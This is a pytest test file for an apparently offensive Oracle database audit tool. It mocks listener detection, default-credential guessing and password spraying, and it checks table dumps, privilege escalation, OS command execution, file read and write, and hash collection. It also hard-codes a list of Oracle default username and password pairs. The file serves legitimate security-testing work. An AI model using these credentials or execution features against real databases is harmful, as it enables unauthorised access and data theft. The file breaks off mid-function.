from __future__ import annotations

import argparse
import json
from pathlib import Path
from typing import Any

import pytest

from redposture_core import stage_oracle as oracle
from tests.stage_runtime_helpers import run_module_targets_for_test


class _FakeOracleClient:
    def __init__(
        self, *, username: str | None = None, password: str | None = None, auth_required: bool = False
    ) -> None:
        self.username = username
        self.password = password
        self.auth_required = auth_required

    def close(self) -> None:
        pass

    def current_context(self) -> dict[str, Any]:
        if self.auth_required and (self.username, self.password) != ("system", "oracle"):
            raise RuntimeError("ORA-01017: invalid username/password")
        return {"session_user": self.username or "ANON", "con_name": "FREEPDB1", "cdb_name": "FREE"}

    def server_banner(self) -> dict[str, Any]:
        return {"version": "23ai", "banner": "Oracle Database 23ai Free"}

    def list_pdbs(self):
        return [{"name": "FREEPDB1", "open_mode": "READ WRITE", "restricted": "NO"}]

    def list_users(self):
        return [{"username": "SYSTEM", "account_status": "OPEN"}]

    def list_roles(self):
        return [{"granted_role": "DBA", "admin_option": "NO"}]

    def list_privileges(self):
        return [{"privilege": "CREATE JOB", "admin_option": "NO"}]

    def list_schemas(self):
        return [{"schema_name": "REDPOSTURE"}]

    def list_tables(self, schema=None):
        return [{"owner": "REDPOSTURE", "table_name": "ACCOUNTS", "num_rows": 2}]

    def dump_table(self, schema, table, *, limit):
        return [{"ID": 1, "USERNAME": "admin", "PASSWORD": "OracleLab!2026"}]

    def query(self, sql, params=None, *, limit=None):
        return [{"VALUE": 1}]

    def check_privesc(self):
        return [
            {"severity": "CRITICAL", "title": "DBA/SYSDBA capability", "result": True, "count": 1, "error": None},
            {"severity": "HIGH", "title": "CREATE ANY PROCEDURE privilege", "result": False, "count": 0, "error": None},
        ]

    def network_service_banners(self):
        return [{"network_service_banner": "TCP/IP NT Protocol Adapter for Linux"}]

    def scheduler_exec(self, command, *, capture_output=False):
        return {
            "ok": True,
            "rowcount": 1,
            "output_available": bool(capture_output),
            "output": "root\n" if capture_output else None,
            "method": "scheduler",
        }

    def java_exec(self, command):
        return {"ok": True, "output": "exit_code=0\nuid=54321(oracle)", "output_available": True}

    def external_table_exec(self, command):
        return {"ok": False, "error": "external table unavailable", "output_available": False}

    def dbms_cloud_exec(self, command):
        return {"ok": False, "error": "dbms_cloud unavailable", "output_available": False}

    def os_read(self, path, *, max_bytes=32767, fs_mode="auto"):
        return {"method": "bfilename", "ok": True, "data": "wallet=WalletPass!2026", "error": None}

    def os_write(self, path, data, *, fs_mode="auto"):
        return {"method": "utl_file", "ok": True, "bytes": len(data), "error": None}

    def os_delete(self, path, *, fs_mode="auto"):
        return {"method": "utl_file", "ok": True, "error": None}

    def wallet_artifacts(self):
        return [{"directory": "DATA_PUMP_DIR", "path": "redposture_wallet_hint.txt", "ok": True}]

    def sensitive_scan(self):
        return [{"owner": "REDPOSTURE", "table_name": "ACCOUNTS", "column_name": "PASSWORD"}]

    def password_hashes(self):
        return [{"name": "SYSTEM", "spare4": "S:hash"}]

    def db_links(self):
        return [{"db_link": "PROD_LINK", "username": "APP", "host": "prod-db"}]


def _patch_open(monkeypatch: pytest.MonkeyPatch, *, auth_required: bool = False) -> None:
    monkeypatch.setattr(
        oracle,
        "tns_listener_command",
        lambda *_args, **_kwargs: {"ok": True, "text": "(DESCRIPTION=(ERR=1189))", "error": None},
    )

    def fake_open(
        host,
        port,
        *,
        service=None,
        sid=None,
        protocol="tcp",
        timeout=1.0,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        username=None,
        password=None,
        as_sysdba=False,
    ):
        if auth_required and username is None:
            raise oracle.OracleAuthError("authentication required")
        if auth_required and (username, password) != ("system", "oracle"):
            raise oracle.OracleAuthError("invalid credentials")
        return _FakeOracleClient(username=username, password=password, auth_required=False)

    class FakeSocket:
        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

    monkeypatch.setattr(oracle, "_open_client", fake_open)
    monkeypatch.setattr(oracle.socket, "create_connection", lambda *_args, **_kwargs: FakeSocket())


def _args(**overrides: object) -> argparse.Namespace:
    base = {
        "targets": "127.0.0.1",
        "hosts": None,
        "port": 1521,
        "ports": None,
        "timeout": 1.0,
        "workers": 2,
        "retries": 0,
        "protocol": "auto",
        "service": "FREEPDB1",
        "sid": None,
        "sid_list": None,
        "service_list": None,
        "wallet": None,
        "ssl_server_dn": None,
        "insecure": False,
        "username": None,
        "password": None,
        "defcreds": False,
        "combo_list": None,
        "user_list": None,
        "pass_list": None,
        "spray_passwords": False,
        "as_sysdba": False,
        "show_pdbs": False,
        "show_users": False,
        "show_roles": False,
        "show_privs": False,
        "show_schemas": False,
        "show_tables": False,
        "schema": None,
        "table": None,
        "dump": None,
        "query": None,
        "privesc_check": False,
        "privesc_chain": False,
        "exec_cmd": None,
        "exec_method": "auto",
        "reverse_shell": None,
        "reverse_shell_type": "bash",
        "os_read": None,
        "os_write": None,
        "download": None,
        "delete": None,
        "wallet_search": False,
        "hashes": False,
        "sensitive_scan": False,
        "dblink_check": False,
        "output": None,
        "output_format": "txt",
        "debug": False,
        "log": None,
        "proxy": None,
    }
    base.update(overrides)
    return argparse.Namespace(**base)


def test_authenticated_backend_metadata_survives_runtime_json(monkeypatch, tmp_path):
    _patch_open(monkeypatch, auth_required=True)
    monkeypatch.setattr(
        _FakeOracleClient,
        "server_banner",
        lambda self: {
            "banner": "Oracle AI Database 26ai Free Release 23.26.3.0.0",
            "version": "23.26.3.0.0",
        },
    )
    output = tmp_path / "identity.jsonl"
    assert (
        oracle.run_oracle_stage(
            _args(username="system", password="oracle", no_color=True, output_format="json", output=str(output)),
            logger=object(),
        )
        == 0
    )
    raw = output.read_text()
    row = json.loads(raw.splitlines()[0])
    assert "\x1b" not in raw
    identity = row["credential_attempts"][0]["credential_capabilities"]["server_implementation"]
    assert identity["product"] == "Oracle Database" and identity["version"] == "23.26.3.0.0"


def test_audit_oracle_open_no_auth_with_details(monkeypatch: pytest.MonkeyPatch) -> None:
    _patch_open(monkeypatch, auth_required=False)
    record = oracle._audit_oracle_host(
        "127.0.0.1",
        1521,
        1.0,
        0,
        protocol="tcp",
        service="FREEPDB1",
        sid=None,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        credential_candidates=[{"username": "system", "password": "oracle", "default": False}],
        as_sysdba=False,
        show_pdbs=True,
        show_users=True,
        show_roles=True,
        show_privs=True,
        show_schemas=True,
        show_tables=True,
        schema="REDPOSTURE",
        table="ACCOUNTS",
        dump_rows=True,
        dump_limit=1,
        query="select 1 from dual",
        privesc_check=True,
        privesc_chain=True,
        exec_cmd="id",
        exec_method="scheduler",
        reverse_shell=None,
        reverse_shell_type="bash",
        os_read="/etc/hostname",
        os_write=None,
        download=None,
        delete=None,
        wallet_search=True,
        hashes=True,
        sensitive_scan=True,
        dblink_check=True,
    )
    assert record["status"] == "valid_credentials"
    assert record["server_version"] == "23ai"
    assert record["pdbs"][0]["name"] == "FREEPDB1"
    assert record["rows"][0]["row"]["USERNAME"] == "admin"
    assert record["privesc_findings"][0]["severity"] == "CRITICAL"
    assert record["privesc_chain"][0]["path"] == "direct_dba"
    assert record["exec_result"]["ok"] is True
    assert record["hashes"][0]["name"] == "SYSTEM"
    assert record["file_results"][0]["ok"] is True


def test_oracle_open_no_auth_is_reported_only_on_detect_line_in_txt() -> None:
    record = {
        "timestamp": "2026-01-01T00:00:00Z",
        "host": "127.0.0.1",
        "port": 1521,
        "status": "open_no_auth",
        "is_oracle": True,
        "auth_required": False,
        "transport_mode": "tcp",
        "connect_service": "FREEPDB1",
    }

    detect_line = oracle._format_detect_record(record, "txt")
    assert "[*] Oracle Database (auth required:False)" in detect_line
    assert oracle._format_record(record, "txt") == ""
    assert json.loads(oracle._format_record(record, "json"))["status"] == "open_no_auth"


def test_audit_oracle_valid_default_credentials(monkeypatch: pytest.MonkeyPatch) -> None:
    _patch_open(monkeypatch, auth_required=True)
    record = oracle._audit_oracle_host(
        "127.0.0.1",
        1521,
        1.0,
        0,
        protocol="tcp",
        service="FREEPDB1",
        sid=None,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        credential_candidates=[{"username": "system", "password": "oracle", "default": True}],
        as_sysdba=False,
        show_pdbs=False,
        show_users=False,
        show_roles=False,
        show_privs=False,
        show_schemas=False,
        show_tables=False,
        schema=None,
        table=None,
        dump_rows=False,
        dump_limit=None,
        query=None,
        privesc_check=False,
        privesc_chain=False,
        exec_cmd=None,
        exec_method="auto",
        reverse_shell=None,
        reverse_shell_type="bash",
        os_read=None,
        os_write=None,
        download=None,
        delete=None,
        wallet_search=False,
        hashes=False,
        sensitive_scan=False,
        dblink_check=False,
    )
    assert record["status"] == "weak_default_creds"
    assert record["credential_attempts"][0]["ok"] is True


def test_oracle_checks_every_credential_and_keeps_first_success(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _patch_open(monkeypatch, auth_required=True)

    selected, attempts, terminal = oracle._try_credentials(
        "127.0.0.1",
        1521,
        1.0,
        protocol="tcp",
        service="FREEPDB1",
        sid=None,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        as_sysdba=False,
        credential_candidates=[
            {"username": "bad", "password": "bad", "default": True},
            {"username": "system", "password": "oracle", "default": True},
            {"username": "dev", "password": "dev", "default": True},
        ],
    )

    assert terminal is None
    assert selected == attempts[1]
    assert [(item["username"], item["ok"]) for item in attempts] == [
        ("bad", False),
        ("system", True),
        ("dev", False),
    ]


def test_audit_oracle_targets_two_pass_debug_and_output(monkeypatch: pytest.MonkeyPatch) -> None:
    _patch_open(monkeypatch, auth_required=False)
    lines: list[str] = []
    debug: list[str] = []
    result = run_module_targets_for_test(
        "oracle",
        hosts=["127.0.0.1"],
        port=1521,
        timeout=1.0,
        retries=0,
        workers=1,
        protocol="tcp",
        service="FREEPDB1",
        sid=None,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        credential_candidates=[{"username": "system", "password": "oracle", "default": False}],
        as_sysdba=False,
        show_pdbs=True,
        show_users=True,
        show_roles=False,
        show_privs=False,
        show_schemas=False,
        show_tables=False,
        schema=None,
        table=None,
        dump_rows=False,
        dump_limit=None,
        query=None,
        privesc_check=True,
        privesc_chain=False,
        exec_cmd=None,
        exec_method="auto",
        reverse_shell=None,
        reverse_shell_type="bash",
        os_read=None,
        os_write=None,
        download=None,
        delete=None,
        wallet_search=False,
        hashes=False,
        sensitive_scan=False,
        dblink_check=False,
        emit_line=lines.append,
        debug_emit=debug.append,
    )
    assert result == (1, 0, 0, 1, 0, 0)
    assert any("Oracle Database" in line for line in lines)
    assert any("PrivEsc Check" in line for line in lines)
    assert any("pass=1 detect start" in item for item in debug)
    assert any("stage2_gate=run" in item for item in debug)


def test_run_oracle_stage_validation_and_json(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    _patch_open(monkeypatch, auth_required=False)
    out = tmp_path / "oracle.jsonl"
    rc = oracle.run_oracle_stage(_args(output=str(out), output_format="json", show_pdbs=True), logger=object())
    assert rc == 0
    assert '"service": "oracle"' in out.read_text(encoding="utf-8")
    assert oracle.run_oracle_stage(_args(service="FREEPDB1", sid="XE"), logger=object()) == 2
    assert oracle.run_oracle_stage(_args(query="delete from users"), logger=object()) == 2
    assert oracle.run_oracle_stage(_args(os_write="badpair"), logger=object()) == 2
    assert oracle.run_oracle_stage(_args(download="badpair"), logger=object()) == 2


def test_run_oracle_stage_reports_credential_and_plan_errors(
    capsys: pytest.CaptureFixture[str],
) -> None:
    assert oracle.run_oracle_stage(_args(user_list="scott"), logger=object()) == 2
    assert oracle.run_oracle_stage(_args(ports="not-a-port"), logger=object()) == 2

    stderr = capsys.readouterr().err
    assert "--user-list and --pass-list must be provided together" in stderr
    assert "failed to parse --port" in stderr


def test_run_oracle_stage_reports_runner_os_error(
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    class FailingRunner:
        def __init__(self, *args, **kwargs) -> None:
            _ = (args, kwargs)

        def run_plan(self, plan):
            _ = plan
            raise OSError("output path is unavailable")

    monkeypatch.setattr(oracle, "AuditCommandRunner", FailingRunner)

    assert oracle.run_oracle_stage(_args(), logger=object()) == 2
    assert "failed to process oracle output: output path is unavailable" in capsys.readouterr().err


def test_run_oracle_stage_credential_file_debug_and_unreachable_warning(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    creds = tmp_path / "creds.txt"
    creds.write_text("system:oracle\n", encoding="utf-8")
    output = tmp_path / "oracle.jsonl"
    captured: dict[str, Any] = {}

    class ZeroDetectionRunner:
        def __init__(self, *args, **kwargs) -> None:
            captured.update(kwargs)
            captured["positional_args"] = args

        def run_plan(self, plan):
            captured["plan"] = plan
            return type("Result", (), {"detected_count": 0, "operational_failure_count": 1})()

    monkeypatch.setattr(oracle, "AuditCommandRunner", ZeroDetectionRunner)
    args = _args(
        username=str(creds),
        defcreds=True,
        debug=True,
        output=str(output),
        output_format="json",
    )

    assert oracle.run_oracle_stage(args, logger=object()) == 1

    plan = captured["plan"]
    assert [(run.username, run.password, run.source) for run in plan.credential_runs] == [
        ("system", "oracle", "file"),
        *[
            (username, password, "default")
            for username, password in sorted(
                oracle._ORACLE_DEFAULT_CREDS, key=lambda pair: (pair[0].lower(), pair[1].lower())
            )
            if (username, password) != ("system", "oracle")
        ],
    ]
    assert callable(args.debug_emit)
    assert captured["console"].structured_output is True
    stderr = capsys.readouterr().err
    assert f"oracle audit started: format=json output={output}" in stderr
    assert "all oracle targets are unreachable" in stderr


def test_run_oracle_stage_accepts_console_without_optional_methods(monkeypatch: pytest.MonkeyPatch) -> None:
    messages: list[str] = []

    class MinimalConsole:
        def __init__(self, debug: bool = False) -> None:
            self.debug = debug

        def info(self, message: str) -> None:
            messages.append(message)

        def error(self, message: str) -> None:
            messages.append(message)

    class ZeroDetectionRunner:
        def __init__(self, *args, **kwargs) -> None:
            _ = (args, kwargs)

        def run_plan(self, plan):
            _ = plan
            return type("Result", (), {"detected_count": 0})()

    monkeypatch.setattr(oracle, "Console", MinimalConsole)
    monkeypatch.setattr(oracle, "AuditCommandRunner", ZeroDetectionRunner)

    args = _args(debug=True)
    assert oracle.run_oracle_stage(args, logger=object()) == 0
    assert callable(args.debug_emit)
    assert messages == ["oracle audit started: format=txt"]


def test_oracle_helpers_parse_credentials_and_targets(tmp_path: Path) -> None:
    combo = tmp_path / "combo.txt"
    combo.write_text("system:oracle\n", encoding="utf-8")
    runs = oracle._credential_runs(None, None, defcreds=True, combo_list=str(combo))
    assert {item["username"] for item in runs} >= {"system", "scott"}
    assert oracle._ORACLE_DEFAULT_CREDS == (
        ("admin", "admin"),
        ("admin", "changeme"),
        ("admin", "oracle"),
        ("admin", "password"),
        ("dbsnmp", "dbsnmp"),
        ("dev", "dev"),
        ("hr", "hr"),
        ("outln", "outln"),
        ("pdbadmin", "oracle"),
        ("pdbadmin", "pdbadmin"),
        ("scott", "scott"),
        ("scott", "tiger"),
        ("sys", "change_on_install"),
        ("sys", "oracle"),
        ("sys", "sys"),
        ("system", "manager"),
        ("system", "oracle"),
        ("system", "system"),
        ("system", "12345678"),
        ("test", "test"),
        ("user", "user"),
    )
    deduplicated = oracle._credential_runs("admin", "password", defcreds=True)
    assert [(item["username"], item["password"], item["default"], item["source"]) for item in deduplicated] == [
        ("admin", "password", False, "explicit"),
        *[
            (username, password, True, "default")
            for username, password in oracle._ORACLE_DEFAULT_CREDS
            if (username, password) != ("admin", "password")
        ],
    ]
    assert oracle._target_candidates("FREEPDB1", None, None, None)[0] == {"service": "FREEPDB1", "sid": None}


def test_run_oracle_stage_expands_default_and_list_credentials(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    combo = tmp_path / "combo.txt"
    combo.write_text("combo_user:combo_pass\n", encoding="utf-8")
    users = tmp_path / "users.txt"
    users.write_text("spray_a\nspray_b\n", encoding="utf-8")
    passwords = tmp_path / "passwords.txt"
    passwords.write_text("shared_secret\n", encoding="utf-8")
    captured_runs: list[tuple[str | None, str | None, str]] = []

    class FakeRunner:
        def __init__(self, *args, **kwargs) -> None:
            _ = (args, kwargs)

        def run_plan(self, plan):
            captured_runs.extend((run.username, run.password, run.source) for run in plan.credential_runs)
            return type("Result", (), {"detected_count": 1})()

    monkeypatch.setattr(oracle, "AuditCommandRunner", FakeRunner)

    rc = oracle.run_oracle_stage(
        _args(
            defcreds=True,
            combo_list=str(combo),
            user_list=str(users),
            pass_list=str(passwords),
            spray_passwords=True,
        ),
        logger=object(),
    )

    assert rc == 0
    assert ("combo_user", "combo_pass", "combo") in captured_runs
    assert ("spray_a", "shared_secret", "spray") in captured_runs
    assert ("spray_b", "shared_secret", "spray") in captured_runs
    assert ("system", "oracle", "default") in captured_runs


def test_run_oracle_stage_defcreds_can_return_weak_default_creds(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    _patch_open(monkeypatch, auth_required=True)
    out = tmp_path / "oracle.jsonl"

    rc = oracle.run_oracle_stage(_args(defcreds=True, output=str(out), output_format="json"), logger=object())

    assert rc == 0
    records = [json.loads(line) for line in out.read_text(encoding="utf-8").splitlines() if line.strip()]
    assert any(record.get("status") == "weak_default_creds" for record in records)


def test_oracle_service_list_is_used_for_auth_fallback(monkeypatch: pytest.MonkeyPatch) -> None:
    def fake_open(
        host,
        port,
        *,
        service=None,
        sid=None,
        protocol="tcp",
        timeout=1.0,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        username=None,
        password=None,
        as_sysdba=False,
    ):
        if service == "BADPDB":
            raise oracle.OracleServiceError("listener does not know service")
        if (username, password) != ("system", "oracle"):
            raise oracle.OracleAuthError("invalid credentials")
        return _FakeOracleClient(username=username, password=password)

    class FakeSocket:
        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

    monkeypatch.setattr(oracle, "_open_client", fake_open)
    monkeypatch.setattr(oracle.socket, "create_connection", lambda *_args, **_kwargs: FakeSocket())
    monkeypatch.setattr(oracle, "tns_service_fingerprint", lambda *_args, **_kwargs: True)
    record = oracle._audit_oracle_host(
        "127.0.0.1",
        1521,
        1.0,
        0,
        protocol="tcp",
        service=None,
        sid=None,
        service_list="BADPDB,FREEPDB1",
        sid_list=None,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        credential_candidates=[{"username": "system", "password": "oracle", "default": False}],
        as_sysdba=False,
        show_pdbs=False,
        show_users=False,
        show_roles=False,
        show_privs=False,
        show_schemas=False,
        show_tables=False,
        schema=None,
        table=None,
        dump_rows=False,
        dump_limit=None,
        query=None,
        privesc_check=False,
        privesc_chain=False,
        exec_cmd=None,
        exec_method="auto",
        reverse_shell=None,
        reverse_shell_type="bash",
        os_read=None,
        os_write=None,
        download=None,
        delete=None,
        wallet_search=False,
        hashes=False,
        sensitive_scan=False,
        dblink_check=False,
    )
    assert record["status"] == "valid_credentials"
    assert record["connect_service"] == "FREEPDB1"
    assert record["service_candidates"] == ["BADPDB", "FREEPDB1"]
    assert all(item.get("service") != "BADPDB" for item in record["credential_attempts"])
    assert any(item.get("service") == "BADPDB" for item in record["listener_targets"])
    assert any(item.get("service") == "FREEPDB1" for item in record["listener_targets"])


def test_oracle_detection_is_reused_and_all_unlocked_defcreds_are_checked(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    status_calls: list[str] = []
    probe_calls: list[str | None] = []
    auth_calls: list[tuple[str, str | None, str | None]] = []

    def fake_status(_host: str, _port: int, command: str, **kwargs: Any) -> dict[str, Any]:
        assert command == "status"
        status_calls.append(str(kwargs["protocol"]))
        return {"ok": True, "text": "(DESCRIPTION=(ERR=1189))", "error": None}

    def fake_open(_host: str, _port: int, **kwargs: Any) -> _FakeOracleClient:
        service = kwargs["service"]
        username = kwargs["username"]
        password = kwargs["password"]
        if username == "REDPOSTURE_PROBE":
            probe_calls.append(service)
            if service not in {"FREEPDB1", "ORCLPDB1"}:
                raise oracle.OracleServiceError("listener does not know service")
            raise oracle.OracleAuthError("invalid credentials")
        auth_calls.append((username, password, service))
        if service != "ORCLPDB1" or (username, password) != ("scott", "tiger"):
            raise oracle.OracleAuthError("invalid credentials")
        return _FakeOracleClient(username=username, password=password)

    monkeypatch.setattr(oracle, "tns_listener_command", fake_status)
    monkeypatch.setattr(oracle, "_open_client", fake_open)
    output = tmp_path / "oracle.jsonl"
    rc = oracle.run_oracle_stage(
        _args(service=None, protocol="auto", defcreds=True, output=str(output), output_format="json"), logger=object()
    )

    assert rc == 0
    assert status_calls == ["tcp"]  # detect once; deep phase uses its cached fingerprint
    assert probe_calls[:2] == ["FREEPDB1", "ORCLPDB1"]
    assert len(probe_calls) == 12  # one transport, one discovery pass
    assert len(auth_calls) == 2 * len(oracle._ORACLE_DEFAULT_CREDS)  # No extra selected-pair login for metadata.
    assert {service for _, _, service in auth_calls} == {"FREEPDB1", "ORCLPDB1"}
    record = json.loads(output.read_text(encoding="utf-8").splitlines()[0])
    assert record["status"] == "weak_default_creds"
    assert len(record["credential_attempts"]) == 2 * len(oracle._ORACLE_DEFAULT_CREDS)
    assert "\x1b[" not in output.read_text(encoding="utf-8")


def test_oracle_skips_remaining_passwords_for_locked_username(monkeypatch: pytest.MonkeyPatch) -> None:
    users_tried: list[str] = []

    def fake_open(_host: str, _port: int, **kwargs: Any) -> _FakeOracleClient:
        username = str(kwargs["username"])
        users_tried.append(username)
        if username == "ADMIN":
            raise oracle.OracleAccountLockedError("account locked")
        raise oracle.OracleAuthError("invalid credentials")

    monkeypatch.setattr(oracle, "_open_client", fake_open)
    winner, attempts, terminal = oracle._try_credentials(
        "127.0.0.1",
        1521,
        1.0,
        protocol="tcp",
        service="FREEPDB1",
        sid=None,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        as_sysdba=False,
        credential_candidates=[
            {"username": "ADMIN", "password": "a"},
            {"username": "admin", "password": "b"},
            {"username": "system", "password": "c"},
        ],
    )
    assert winner is None
    assert users_tried == ["ADMIN", "system"]
    assert len(attempts) == 2
    assert terminal == "account_locked"


def test_oracle_status_blocked_uses_confirmed_tcps_protocol_for_remaining_services(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    attempts: list[tuple[str, str | None]] = []

    monkeypatch.setattr(
        oracle,
        "tns_listener_command",
        lambda *_args, **_kwargs: {"ok": False, "error": "status denied"},
    )

    def fake_open(_host: str, _port: int, **kwargs: Any) -> _FakeOracleClient:
        proto, service = kwargs["protocol"], kwargs["service"]
        attempts.append((proto, service))
        if proto == "tcp":
            raise ConnectionError("TLS required")
        if kwargs["username"] == "REDPOSTURE_PROBE":
            if service == "FIRST":
                raise oracle.OracleServiceError("listener does not know service")
            raise oracle.OracleAuthError("invalid credentials")
        raise oracle.OracleAuthError("invalid credentials")

    monkeypatch.setattr(oracle, "_open_client", fake_open)
    monkeypatch.setattr(oracle, "tns_service_fingerprint", lambda *_args, **kwargs: kwargs["protocol"] == "tcps")
    output = tmp_path / "oracle.jsonl"
    assert (
        oracle.run_oracle_stage(
            _args(
                service=None,
                service_list="FIRST,SECOND",
                output=str(output),
                output_format="json",
            ),
            logger=object(),
        )
        == 0
    )
    assert ("tcps", "SECOND") in attempts
    assert ("tcp", "SECOND") not in attempts
    record = json.loads(output.read_text(encoding="utf-8").splitlines()[0])
    assert record["is_oracle"] is True
    assert any(row["service"] == "SECOND" and row["protocol"] == "tcps" for row in record["listener_targets"])


def test_oracle_unconfirmed_descriptor_does_not_try_passwords(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setattr(
        oracle,
        "tns_listener_command",
        lambda *_args, **_kwargs: {"ok": True, "text": "(DESCRIPTION=(ERR=1189))", "error": None},
    )
    attempted_users: list[str] = []

    def fake_open(_host: str, _port: int, **kwargs: Any) -> _FakeOracleClient:
        username = str(kwargs["username"])
        attempted_users.append(username)
        raise oracle.OracleServiceError("listener does not know service")

    monkeypatch.setattr(oracle, "_open_client", fake_open)
    output = tmp_path / "oracle.jsonl"
    assert (
        oracle.run_oracle_stage(
            _args(service="MISSING", username="system", password="oracle", output=str(output), output_format="json"),
            logger=object(),
        )
        == 0
    )
    assert attempted_users == ["REDPOSTURE_PROBE"]
    record = json.loads(output.read_text(encoding="utf-8").splitlines()[0])
    assert record["is_oracle"] is True
    assert record["credential_verification_status"] == "unavailable"
    assert not record.get("credential_attempts")


@pytest.mark.parametrize(
    ("argv", "expected_endpoints", "expected_workers"),
    [
        (["-t", "127.0.0.1"], 3, 64),
        (["-t", "10.0.0.1-10.0.3.231", "--port", "1521"], 999, 64),
        (["-t", "10.0.0.1-10.0.3.232", "--port", "1521"], 1000, 128),
        (["-t", "10.0.0.1-10.0.1.78"], 1002, 128),
        (["-t", "127.0.0.1", "--workers", "16"], 3, 16),
        (["-t", "10.0.0.1-10.0.3.232", "--port", "1521", "-w", "7"], 1000, 7),
        (["-t", "10.0.0.1-10.0.3.232", "--port", "1521", "-w", "256"], 1000, 256),
    ],
)
def test_oracle_uses_shared_worker_profile_and_preserves_explicit_workers(
    argv: list[str], expected_endpoints: int, expected_workers: int
) -> None:
    from redposture_core.cli_args import parse_args

    args = parse_args(["oracle", *argv])
    plan = oracle.build_oracle_plan(args)
    assert plan.target_count == expected_endpoints
    assert plan.workers == expected_workers
    assert args.workers == expected_workers
    assert args._audit_worker_profile["workers"] == expected_workers


def test_oracle_restricted_listener_skips_descriptor_guesses_and_keeps_txt_clean(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    status_calls: list[str] = []

    def fake_status(_host: str, _port: int, command: str, **_kwargs: Any) -> dict[str, Any]:
        status_calls.append(command)
        return {
            "ok": True,
            "text": "(DESCRIPTION=(ERR=1194))",
            "listener_restricted": True,
            "error": None,
        }

    monkeypatch.setattr(oracle, "tns_listener_command", fake_status)
    monkeypatch.setattr(
        oracle,
        "_open_client",
        lambda *_args, **_kwargs: pytest.fail("restricted listener must not trigger guessed logins"),
    )
    output = tmp_path / "oracle.txt"
    rc = oracle.run_oracle_stage(
        _args(service=None, protocol="tcp", no_color=True, output=str(output)), logger=object()
    )
    text = output.read_text(encoding="utf-8")
    assert rc == 0
    assert status_calls == ["status"]
    assert "Oracle Database" in text
    assert "\x1b[" not in text


def test_oracle_foreign_status_does_not_confirm_service(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setattr(
        oracle,
        "tns_listener_command",
        lambda *_args, **_kwargs: {"ok": True, "text": "HTTP/1.1 200 OK", "error": None},
    )
    usernames: list[str] = []

    def fake_open(_host: str, _port: int, **kwargs: Any) -> _FakeOracleClient:
        usernames.append(str(kwargs["username"]))
        raise oracle.OracleClientError("network close")

    monkeypatch.setattr(oracle, "_open_client", fake_open)
    monkeypatch.setattr(oracle, "tns_service_fingerprint", lambda *_args, **_kwargs: False)
    output = tmp_path / "foreign.jsonl"
    oracle.run_oracle_stage(
        _args(
            service=None,
            protocol="tcp",
            username="system",
            password="oracle",
            output=str(output),
            output_format="json",
        ),
        logger=object(),
    )
    record = json.loads(output.read_text(encoding="utf-8").splitlines()[0])
    assert record["is_oracle"] is False
    assert usernames == []
    assert oracle._status_confirms_oracle({"ok": True, "text": "HTTP/1.1 200 OK"}) is False


def test_oracle_reuses_discovered_descriptor_for_ordered_credential_batch(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    listener_probe_calls = 0
    credential_batches: list[list[tuple[str, str]]] = []

    class FakeSocket:
        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

    def fake_probe_listener_targets(*_args: object, **_kwargs: object) -> list[dict[str, object]]:
        nonlocal listener_probe_calls
        listener_probe_calls += 1
        return [
            {
                "protocol": "tcp",
                "service": "FREEPDB1",
                "sid": None,
                "status": "accepted",
                "exists": True,
                "auth_required": True,
                "error": None,
            }
        ]

    def fake_try_credentials(*_args: object, **kwargs: object):
        candidates = list(kwargs["credential_candidates"])
        credential_batches.append([(str(item["username"]), str(item["password"])) for item in candidates])
        winner = candidates[-1]
        attempt = {
            "username": winner["username"],
            "password": winner["password"],
            "ok": True,
            "default": False,
            "source": winner["source"],
            "error": None,
        }
        return attempt, [attempt], None

    monkeypatch.setattr(oracle.socket, "create_connection", lambda *_args, **_kwargs: FakeSocket())
    monkeypatch.setattr(oracle, "tns_service_fingerprint", lambda *_args, **_kwargs: True)
    monkeypatch.setattr(oracle, "_probe_listener_targets", fake_probe_listener_targets)
    monkeypatch.setattr(oracle, "_try_credentials", fake_try_credentials)
    monkeypatch.setattr(oracle, "_open_client", lambda *_args, **_kwargs: _FakeOracleClient())
    monkeypatch.setattr(oracle, "_collect_oracle_data", lambda *_args, **_kwargs: {"error": None})

    record = oracle._audit_oracle_host(
        "127.0.0.1",
        1521,
        1.0,
        0,
        protocol="tcp",
        service="FREEPDB1",
        sid=None,
        wallet=None,
        ssl_server_dn=None,
        insecure=False,
        credential_candidates=[
            {"username": "bad", "password": "bad", "default": False, "source": "file"},
            {"username": "good", "password": "good", "default": False, "source": "file"},
        ],
        as_sysdba=False,
        show_pdbs=False,
        show_users=False,
        show_roles=False,
        show_privs=False,
        show_schemas=False,
        show_tables=False,
        schema=None,
        table=None,
        dump_rows=False,
        dump_limit=None,
        query=None,
        privesc_check=False,
        privesc_chain=False,
        exec_cmd=None,
        exec_method="auto",
        reverse_shell=None,
        reverse_shell_type="bash",
        os_read=None,
        os_write=None,
        download=None,
        delete=None,
        wallet_search=False,
        hashes=False,
        sensitive_scan=False,
        dblink_check=False,
    )

    assert record["status"] == "valid_credentials"
    assert listener_probe_calls == 1
    assert credential_batches == [[("bad", "bad"), ("good", "good")]]


def test_oracle_auth_error_statuses(monkeypatch: pytest.MonkeyPatch) -> None:
    def fake_open(
        host,
        port,
        *,
        service=None,
        sid=None,
        protocol="tcp",
